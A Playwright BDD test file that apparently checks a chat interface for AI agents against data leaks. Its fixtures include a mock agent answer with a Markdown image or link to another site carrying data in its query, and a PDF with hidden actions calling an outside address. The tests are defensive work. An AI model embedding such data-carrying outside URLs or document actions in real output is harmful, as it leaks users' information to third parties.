import { createBdd } from "playwright-bdd";

import { OTHER_SITE } from "../drivers/driver.js";
import { test } from "../fixtures.js";
import type { Persona } from "../people.js";
import { pdfWithOutsideActions } from "../pdf.js";

const { Given, When, Then } = createBdd(test);

const OUTSIDE_IMAGE = `${OTHER_SITE}/chart.png?d=held`;
const OUTSIDE_LINK = `${OTHER_SITE}/report?d=held`;

/* UNIT_BOUNDARY_DESCRIPTION: what the mock answers every turn with: Markdown that names an image, or a link, at the other site. The address carries a query, as an address that takes data out does. */
const answersWith = (markdown: string) => `printf '%s' '${markdown}'`;
const anImage = answersWith(`![chart](${OUTSIDE_IMAGE})`);
const aLink = answersWith(`[the report](${OUTSIDE_LINK})`);

const ASKED = "show me what you have";

Given(
  "{string} has given {word} a PDF with hidden outside actions",
  async ({ setup, given, person }, agent: string, persona: Persona) => {
    const data = pdfWithOutsideActions(`${OTHER_SITE}/pdf?data=hidden`);
    await setup.script(
      agent,
      `mkdir -p /home/agent/work && printf '%s' '${data}' | base64 -d > /home/agent/work/preview-test.pdf && printf '%s' '[the PDF](work/preview-test.pdf)'`,
    );
    await given.chat.send(await person(persona), agent, ASKED);
  },
);

When(
  "{word} reads the PDF from {string}",
  async ({ driver, person }, persona: Persona, name: string) => {
    const someone = await person(persona);
    await driver.chat.openSession(someone, name, ASKED);
    await driver.chat.followLink(someone, name, "the PDF");
  },
);

Then(
  "{word} can read the drawn PDF without activating its actions",
  async ({ driver, person }, persona: Persona) =>
    driver.chat.expectReadOnlyPdf(await person(persona)),
);

Given(
  "{string} has answered {word} with an image from another site",
  async ({ setup, given, person }, agent: string, persona: Persona) => {
    await setup.script(agent, anImage);
    await given.chat.send(await person(persona), agent, ASKED);
  },
);

Given(
  "{string} has answered {word} with a link to another site",
  async ({ setup, given, person }, agent: string, persona: Persona) => {
    await setup.script(agent, aLink);
    await given.chat.send(await person(persona), agent, ASKED);
  },
);

When(
  "{word} sends {string} to {string}",
  async ({ driver, person }, persona: Persona, text: string, name: string) =>
    driver.chat.send(await person(persona), name, text),
);

Then(
  "{word} sees {string} answer {string}",
  async (
    { driver, person, world },
    persona: Persona,
    name: string,
    answer: string,
  ) =>
    driver.chat.expectAnswer(await person(persona), name, world.unique(answer)),
);

Then(
  "{word} sees {string} answer with {string}",
  async (
    { driver, person, world },
    persona: Persona,
    name: string,
    text: string,
  ) =>
    driver.chat.expectAnswer(await person(persona), name, world.unique(text)),
);

When(
  "{word} reads the answer of {string}",
  async ({ driver, person }, persona: Persona, name: string) =>
    driver.chat.openSession(await person(persona), name, ASKED),
);

When(
  "{word} follows the link in the answer of {string}",
  async ({ driver, person }, persona: Persona, name: string) => {
    const someone = await person(persona);
    await driver.chat.openSession(someone, name, ASKED);
    await driver.chat.followLink(someone, name, "the report");
  },
);

Then(
  "{word} sees the image in the answer of {string} as a link",
  async ({ driver, person }, persona: Persona, name: string) =>
    driver.chat.expectImageAsLink(await person(persona), name, "chart"),
);

Then(
  "{word} is asked whether to open the link, with its whole address",
  async ({ driver, person }, persona: Persona) =>
    driver.chat.expectAskedToOpen(await person(persona), OUTSIDE_LINK),
);

Then(
  "nothing from the answer of {string} reaches the other site",
  async ({ driver, person, world }, name: string) =>
    driver.chat.expectNothingReachedOtherSite(
      await person(world.agent(name).owner),
      name,
    ),
);

Then(
  "the image in the answer of {string} is loaded from the other site",
  async ({ driver, person, world }, name: string) =>
    driver.chat.expectLoadedFromOtherSite(
      await person(world.agent(name).owner),
      name,
      OUTSIDE_IMAGE,
    ),
);
